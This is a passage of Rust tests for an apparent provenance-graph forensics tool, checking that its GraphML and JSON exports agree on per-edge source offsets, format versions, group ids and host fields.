    let mut b = aetia_graph::GraphBuilder::new("fixture", "graphml-dispatch-count");
    for (n, (entity, file)) in [(1u128, 11u128), (2, 12)].into_iter().enumerate() {
        let attrs = NodeAttrs {
            pid: Some(7),
            cmdline: Some(format!("run{}", "\u{1}".repeat(n + 1))),
            ..NodeAttrs::default()
        };
        b.push(Event {
            ts: Timestamp(1_000),
            kind: EdgeKind::Write,
            src: EntityRef {
                id: EntityId(entity),
                kind: NodeKind::Process,
                attrs,
            },
            dst: EntityRef {
                id: EntityId(file),
                kind: NodeKind::File,
                attrs: NodeAttrs {
                    path: Some(format!("/tmp/out{n}")),
                    ..NodeAttrs::default()
                },
            },
            source_offset: n as u64,
        });
    }
    let g = b.freeze(Fidelity::unqualified());
    // Per process and written once: rewriting a snapshot truncates a file
    // another test may be mapping.
    let dir = std::env::temp_dir().join(format!("aetia-graphml-dispatch-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("dirty.aetia");
    g.write_snapshot(&path).unwrap();

    let (out, _) = run_closure_query(
        &path,
        QueryKind::Why,
        "pid:7",
        None,
        None,
        None,
        no_budgets(),
        Format::Graphml,
        false,
        false,
        false,
    )
    .unwrap();
    assert_eq!(out.matches("<graph ").count(), 2, "{out}");
    // One per graph, each carrying the document-wide total.
    assert_eq!(out.matches(r#"key="d_unrepresentable_chars""#).count(), 2);
    assert_eq!(
        out.matches(r#"<data key="d_unrepresentable_chars">3</data>"#)
            .count(),
        2,
        "{out}"
    );
}

/// Source offsets keyed by the graph they appear in and the edge that carries
/// them. The graph index is part of the key because a multi-match selector
/// emits one `<graph>` per match and the same snapshot edge can appear in more
/// than one of them, so an edge id alone is not unique in the document.
type Offsets = std::collections::BTreeMap<(usize, u64), Vec<u64>>;

/// Every edge's `source_offsets` in the GraphML export, keyed by the graph
/// index and the edge id parsed out of `g{index}_e{id}`, with each edge's own
/// `source_offset_count` checked against the list it counts.
///
/// Absent offsets mean an empty list: `edge_element` omits the datum when an
/// edge carries none, which is the one documented place where absent and empty
/// are the same fact (§13.4.6). The count datum is emitted either way, so a
/// zero count still has to agree with an empty list.
fn graphml_edge_offsets(xml: &str) -> Offsets {
    use quick_xml::events::Event;
    use quick_xml::reader::Reader;

    let mut reader = Reader::from_str(xml);
    let mut out = Offsets::new();
    let mut buf = Vec::new();
    // The edge currently open, its offsets, and its declared count.
    let mut edge: Option<(usize, u64)> = None;
    let mut offsets: Option<Vec<u64>> = None;
    let mut declared: Option<usize> = None;
    let mut key: Option<String> = None;

    loop {
        match reader.read_event_into(&mut buf).expect("well-formed xml") {
            Event::Eof => break,
            Event::Start(e) => {
                let name = e.name().as_ref().to_owned();
                if name == "edge" {
                    let mut id = None;
                    for a in e.attributes() {
                        let a = a.expect("good attribute");
                        if a.key.as_ref() == "id" {
                            let v = a
                                .normalized_value(quick_xml::XmlVersion::Implicit1_0)
                                .expect("decodable attribute");
                            // `g10_e12` -> (10, 12). Split rather than trim a
                            // fixed width: the graph index is not one digit
                            // forever, and a selector matching ten entities is
                            // the first thing that would break that.
                            let (graph, num) =
                                v.split_once("_e").expect("edge id is g{index}_e{id}");
                            let graph = graph
                                .strip_prefix('g')
                                .expect("graph part of an edge id starts with g")
                                .parse::<usize>()
                                .expect("numeric graph index");
                            id = Some((graph, num.parse::<u64>().expect("numeric edge id")));
                        }
                    }
                    edge = Some(id.expect("edge without an id"));
                    offsets = None;
                    declared = None;
                } else if name == "data" {
                    for a in e.attributes() {
                        let a = a.expect("good attribute");
                        if a.key.as_ref() == "key" {
                            key = Some(
                                a.normalized_value(quick_xml::XmlVersion::Implicit1_0)
                                    .expect("decodable attribute")
                                    .into_owned(),
                            );
                        }
                    }
                }
            }
            Event::Text(t) => {
                let text = t
                    .xml_content(quick_xml::XmlVersion::Implicit1_0)
                    .into_owned();
                match key.as_deref() {
                    Some("d_source_offsets") if edge.is_some() => {
                        let mut v: Vec<u64> = text
                            .split_whitespace()
                            .map(|o| o.parse().expect("numeric offset"))
                            .collect();
                        v.sort_unstable();
                        offsets = Some(v);
                    }
                    Some("d_source_offset_count") if edge.is_some() => {
                        declared = Some(text.trim().parse().expect("numeric count"));
                    }
                    _ => {}
                }
            }
            Event::End(e) => {
                let name = e.name().as_ref().to_owned();
                if name == "data" {
                    key = None;
                } else if name == "edge" {
                    let id = edge.take().expect("</edge> without <edge>");
                    let offs = offsets.take().unwrap_or_default();
                    let n = declared.take().expect("edge without a source_offset_count");
                    assert_eq!(
                        n,
                        offs.len(),
                        "edge {id:?} declares {n} offsets and carries {}",
                        offs.len()
                    );
                    assert!(
                        out.insert(id, offs).is_none(),
                        "edge id {id:?} appears twice"
                    );
                }
            }
            _ => {}
        }
        buf.clear();
    }
    out
}

/// The offsets in one `edges` array, keyed under `graph`.
fn json_offsets_from(edges: &serde_json::Value, graph: usize, out: &mut Offsets) {
    for e in edges.as_array().expect("edges array") {
        let id = e["id"].as_u64().expect("numeric edge id");
        let mut offs: Vec<u64> = e["source_offsets"]
            .as_array()
            .expect("source_offsets array")
            .iter()
            .map(|o| o.as_u64().expect("numeric offset"))
            .collect();
        offs.sort_unstable();
        assert!(
            out.insert((graph, id), offs).is_none(),
            "edge id {id} appears twice in graph {graph} of the JSON document"
        );
    }
}

/// A closure document's offsets. `results[i]` is the answer GraphML emits as
/// `g{i}`, so the result's position is the graph index.
fn json_closure_offsets(json: &str) -> Offsets {
    let doc: serde_json::Value = serde_json::from_str(json).expect("valid json");
    let mut out = Offsets::new();
    for (i, r) in doc["results"]
        .as_array()
        .expect("results array")
        .iter()
        .enumerate()
    {
        json_offsets_from(&r["edges"], i, &mut out);
    }
    out
}

/// Both documents carry the same offsets on the same edges, and the comparison
/// was not empty.
///
/// The non-vacuity check is not decoration: every assertion here is an equality
/// between two maps, and two empty maps are equal. Without it a fixture that
/// stopped carrying offsets would turn this into a test that passes against
/// anything.
fn assert_offsets_agree(json: Offsets, graphml: &str, what: &str) {
    assert!(!json.is_empty(), "{what}: the answer carried no edges");
    let total: usize = json.values().map(Vec::len).sum();
    assert!(total > 0, "{what}: the answer carried no source offsets");
    assert_eq!(graphml_edge_offsets(graphml), json, "{what}");
}

/// Every source offset the GraphML export carries is the same offset, on the
/// same edge, that the query JSON carries for the same answer.
///
/// This is the one agreement between the two documents that reading them
/// cannot establish. `source_offsets` is the evidence an answer rests on — the
/// byte ranges of the source log that produced each edge — and the two
/// renderers derive it independently: JSON emits an array, GraphML a
/// space-joined string plus a separate count. A renderer that dropped an
/// offset, or attached one to the wrong edge, would leave both documents
/// individually well-formed, each passing its own gate, and quietly
/// disagreeing about which bytes support the answer.
///
/// The comparison is **per edge**. A document-wide multiset of every offset
/// would pass even if every offset were attached to the wrong edge, which is
/// exactly the failure worth catching.
#[test]
fn graphml_and_json_agree_on_every_source_offset() {
    let snap = snapshot("wget-drop");
    let run = |format| {
        run_closure_query(
            &snap,
            QueryKind::Why,
            "pid:4721",
            None,
            None,
            None,
            no_budgets(),
            format,
            false,
            false,
            false,
        )
        .unwrap()
        .0
    };
    assert_offsets_agree(
        json_closure_offsets(&run(Format::Json)),
        &run(Format::Graphml),
        "why pid:4721 on wget-drop",
    );
}

/// The same agreement where the selector matches two entities, so the document
/// holds `g0` and `g1`.
///
/// This is the case the single-match test cannot reach: with one graph, an edge
/// id is unique on its own and keying by graph index proves nothing. Here the
/// two answers are different subgraphs of one snapshot, so a renderer that
/// wrote the first graph's offsets into the second, or numbered its graphs from
/// the wrong end, disagrees with the JSON per edge while still emitting every
/// offset the answer holds.
#[test]
fn graphml_and_json_agree_on_offsets_across_several_graphs() {
    let snap = snapshot("recreated-path");
    let run = |format| {
        run_closure_query(
            &snap,
            QueryKind::Why,
            "path:/tmp/vUgefal",
            None,
            None,
            None,
            no_budgets(),
            format,
            false,
            false,
            false,
        )
        .unwrap()
        .0
    };
    let graphml = run(Format::Graphml);
    // The premise of this test, asserted rather than assumed: a later fixture
    // change that collapsed these two identities into one would leave every
    // assertion below passing for the wrong reason.
    assert_eq!(
        graphml.matches("<graph ").count(),
        2,
        "this selector is expected to match two entities"
    );
    assert!(graphml.contains(r#"<graph id="g1""#), "{graphml}");

    let json = json_closure_offsets(&run(Format::Json));
    assert!(
        json.keys().any(|(g, _)| *g == 1),
        "the JSON document carried no second answer: {:?}",
        json.keys().collect::<Vec<_>>()
    );
    assert_offsets_agree(json, &graphml, "why path:/tmp/vUgefal on recreated-path");
}

/// The same agreement for a `path` answer, which both formats build by a
/// different route: GraphML emits the hops rather than a closure, and the JSON
/// comes from `render_json_path` rather than `subgraph_json`.
///
/// Both documents still wrap one answer the same way — JSON under `results[0]`
/// and GraphML as `g0` — so the closure reader works unchanged here. That is a
/// property of the two formats, not an accident of this test: a path answer
/// that stopped being wrapped would fail here rather than silently skip.
///
/// Unlike the multi-graph and multi-offset cases, this one was **not** shown to
/// catch a mutation nothing else catches: dropping a route edge is already
/// caught by `a_route_is_a_graph_of_its_hops`, and the offsets themselves come
/// from the shared `edge_element`, so a mutation there fails all four of these.
/// It is kept as a cheap guard on the second document shape, not claimed as new
/// coverage.
#[test]
fn graphml_and_json_agree_on_a_path_answer_s_offsets() {
    let snap = snapshot("wget-drop");
    let run = |format| {
        run_path_query(
            &snap,
            "pid:4721",
            "/tmp/vUgefal",
            None,
            "0",
            format,
            false,
            false,
        )
        .unwrap()
        .0
    };
    assert_offsets_agree(
        json_closure_offsets(&run(Format::Json)),
        &run(Format::Graphml),
        "path pid:4721 -> /tmp/vUgefal on wget-drop",
    );
}

/// The same agreement for an edge carrying more than one offset.
///
/// Every shared fixture gives each edge exactly one, so nothing above
/// distinguishes "the offsets agree" from "the single offset agrees" — a
/// renderer emitting only the first, or only the last, of an edge's offsets
/// would pass all three. Duplicate-edge collapse is what produces several: two
/// events agreeing on source, destination, kind **and** timestamp become one
/// edge holding both offsets.
///
/// The graph is built here rather than added to the shared fixtures, which
/// would reach the goldens, the bench and the eval harness.
#[test]
fn graphml_and_json_agree_when_one_edge_carries_several_offsets() {
    use aetia_model::{
        EdgeKind, EntityId, EntityRef, Event, Fidelity, NodeAttrs, NodeKind, Timestamp,
    };
    let mut b = aetia_graph::GraphBuilder::new("fixture", "offsets-crosscheck-collapse");
    for off in [5u64, 9, 23] {
        b.push(Event {
            ts: Timestamp(1_000),
            kind: EdgeKind::Write,
            src: EntityRef {
                id: EntityId(1),
                kind: NodeKind::Process,
                attrs: NodeAttrs {
                    pid: Some(31),
                    ..NodeAttrs::default()
                },
            },
            dst: EntityRef {
                id: EntityId(2),
                kind: NodeKind::File,
                attrs: NodeAttrs {
                    path: Some("/tmp/collapsed".into()),
                    ..NodeAttrs::default()
                },
            },
            source_offset: off,
        });
    }
    b.dedupe_edges();
    let g = b.freeze(Fidelity::unqualified());
    // Per process and written once: rewriting a snapshot truncates a file
    // another test may be mapping.
    let dir = std::env::temp_dir().join(format!("aetia-offsets-collapse-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join("collapsed.aetia");
    g.write_snapshot(&path).unwrap();

    let run = |format| {
        run_closure_query(
            &path,
            QueryKind::Why,
            "path:/tmp/collapsed",
            None,
            None,
            None,
            no_budgets(),
            format,
            false,
            false,
            false,
        )
        .unwrap()
        .0
    };
    let json = json_closure_offsets(&run(Format::Json));
    // The premise: collapse really did leave one edge holding three offsets.
    // Without this, a build that stopped collapsing would silently return this
    // test to the single-offset case the others already cover.
    assert_eq!(
        json.values().map(Vec::len).max(),
        Some(3),
        "expected one edge carrying three offsets: {json:?}"
    );
    assert_offsets_agree(json, &run(Format::Graphml), "a collapsed edge's offsets");
}

/// `docs/design.md` prints a specimen of each JSON document this crate writes,
/// and both specimens carry `"format_version"`. Every other value in them is a
/// placeholder a reader cannot mistake for a fact (`0`, `""`, `"..."`); the
/// version is the one field that reads as current state, so a stale number
/// there tells a reader their snapshot is a version it is not.
///
/// Both specimens said 9 while `FORMAT_VERSION` was 10. They had been stale
/// since the format moved, with nothing to catch it: six further doc sites
/// named a superseded format at the same time, three format changes apart.
///
/// Keyed on the JSON field rather than on the prose around it, so rewording
/// the sections cannot break this and a version bump cannot slip past it.
#[test]
fn the_specimen_documents_name_the_current_snapshot_format() {
    let doc = std::fs::read_to_string(
        std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("../../docs/design.md")
            .canonicalize()
            .expect("docs/design.md"),
    )
    .expect("read docs/design.md");

    let want = format!("\"format_version\": {}", aetia_graph::FORMAT_VERSION);
    let found: Vec<&str> = doc
        .match_indices("\"format_version\":")
        .map(|(i, _)| {
            let rest = &doc[i..];
            &rest[..rest.find(',').unwrap_or(rest.len()).min(32)]
        })
        .collect();

    assert!(
        !found.is_empty(),
        "the specimens lost their format_version field; this test guards nothing now"
    );
    for site in &found {
        assert!(
            site.starts_with(&want),
            "docs/design.md specimen says `{site}`, but FORMAT_VERSION is {}. \
             Update the specimen documents in §13 when the format moves.",
            aetia_graph::FORMAT_VERSION
        );
    }
}

/// `Group`'s gid reaches the query document, and gid 0 is a value.
///
/// The text and dot renderers showed a `Group` node's gid from the day the
/// node kind shipped; this document did not, so the same query read
/// differently by format and `Group` was the one node kind whose sole
/// attribute had no JSON key. Closing it moves this document's version, which
/// is why it waited for a change that moves it anyway.
///
/// Built here rather than taken from the shared fixtures, for the reason
/// `dedupe_equivalence.rs` builds its own: no fixture carries a `Group` node,
/// and every golden therefore renders `"gid": null` whatever the code does.
/// The three cases mirror the text renderer's own test, so a gid reads the
/// same whichever format printed it.
///
/// gid 0 against null is the assertion that matters. 0 is root's group and a
/// real value, so a renderer that folded absence and zero together would lose
/// the distinction the text renderer spells out as `(unknown)`.
#[test]
fn a_group_nodes_gid_reaches_the_query_document_and_zero_is_not_absence() {
    use aetia_model::{EdgeKind, EntityId, EntityRef, Event, Fidelity, NodeKind, Timestamp};

    let mut b = aetia_graph::GraphBuilder::new("test", "0.1.0");
    let mut g1000 = EntityRef::new(EntityId(1), NodeKind::Group);
    g1000.attrs.gid = Some(1000);
    let mut g0 = EntityRef::new(EntityId(2), NodeKind::Group);
    g0.attrs.gid = Some(0);
    let gnone = EntityRef::new(EntityId(3), NodeKind::Group);
    let mut p = EntityRef::new(EntityId(4), NodeKind::Process);
    p.attrs.pid = Some(7);
    for (i, g) in [g1000, g0, gnone].into_iter().enumerate() {
        b.push(Event {
            ts: Timestamp(1 + i as i64),
            kind: EdgeKind::RunsAsGroup,
            src: g,
            dst: p.clone(),
            source_offset: i as u64,
        });
    }
    let dir = std::env::temp_dir().join(format!("aetia-gid-{}", std::process::id()));
    std::fs::create_dir_all(&dir).expect("dir");
    let path = dir.join("gid.aetia");
    b.freeze(Fidelity::unqualified())
        .write_snapshot(&path)
        .expect("snapshot");

    let (out, _) = run_closure_query(
        &path,
        QueryKind::Why,
        "pid:7",
        None,
        None,
        None,
        no_budgets(),
        Format::Json,
        false,
        false,
        false,
    )
    .expect("query");
    let v: serde_json::Value = serde_json::from_str(&out).expect("json");

    let gids: Vec<&serde_json::Value> = v["results"][0]["nodes"]
        .as_array()
        .expect("nodes")
        .iter()
        .filter(|n| n["kind"] == "Group")
        .map(|n| &n["gid"])
        .collect();
    assert_eq!(gids.len(), 3, "three groups in the closure: {out}");

    let present: Vec<u64> = gids.iter().filter_map(|g| g.as_u64()).collect();
    assert!(present.contains(&1000), "gid 1000 is rendered: {out}");
    assert!(
        present.contains(&0),
        "gid 0 is rendered as 0, never folded into absence: {out}"
    );
    assert_eq!(
        gids.iter().filter(|g| g.is_null()).count(),
        1,
        "the group with no gid renders null, and only that one: {out}"
    );
}

fn two_hosts(kind: &str, host: Option<&str>, format: Format) -> String {
    let (path, b) = (snapshot("two-hosts"), no_budgets());
    let sel = "/etc/passwd";
    let out = match kind {
        "path" => run_path_query(&path, sel, "pid:100", host, "0", format, false, false),
        _ => run_closure_query(
            &path,
            QueryKind::Impact,
            sel,
            None,
            host,
            None,
            b,
            format,
            false,
            false,
            false,
        ),
    };
    out.expect("answers").0
}

#[test]
fn json_says_the_host_of_each_node_and_the_one_asked_for() {
    for kind in ["impact", "path"] {
        for host in [None, Some("Beta")] {
            let out = two_hosts(kind, host, Format::Json);
            let v: serde_json::Value = serde_json::from_str(&out).unwrap();
            assert_eq!(v["schema_version"], 7);
            let first = &v["results"][0];
            assert_eq!(first["query"]["host"], serde_json::json!(host), "{kind}");
            let want = if host.is_some() { "beta" } else { "alpha" };
            assert_eq!(first["nodes"][0]["host"], want, "{kind}");
        }
    }
    let v = why_doc("wget-drop", "/tmp/vUgefal", no_budgets());
    let node = v["results"][0]["nodes"][0].as_object().unwrap();
    assert_eq!(
        node.get("host"),
        Some(&serde_json::Value::Null),
        "present, and null"
    );
}

#[test]
fn graphml_says_the_host_of_each_node_and_the_one_asked_for() {
    for kind in ["impact", "path"] {
        let out = two_hosts(kind, Some("beta"), Format::Graphml);
        assert!(
            out.contains(r#"<data key="d_export_schema_version">5</data>"#),
            "{out}"
        );
        assert!(
            out.contains(r#"<data key="d_host_filter">beta</data>"#),
            "{out}"
        );
        assert_eq!(
            out.matches(r#"<data key="d_host">beta</data>"#).count(),
            2,
            "{out}"
        );
        let out = two_hosts(kind, None, Format::Graphml);
        assert!(!out.contains(r#"<data key="d_host_filter">"#), "{out}");
        assert!(
            out.contains(r#"<key id="d_host_filter" for="graph""#),
            "{out}"
        );
    }
}
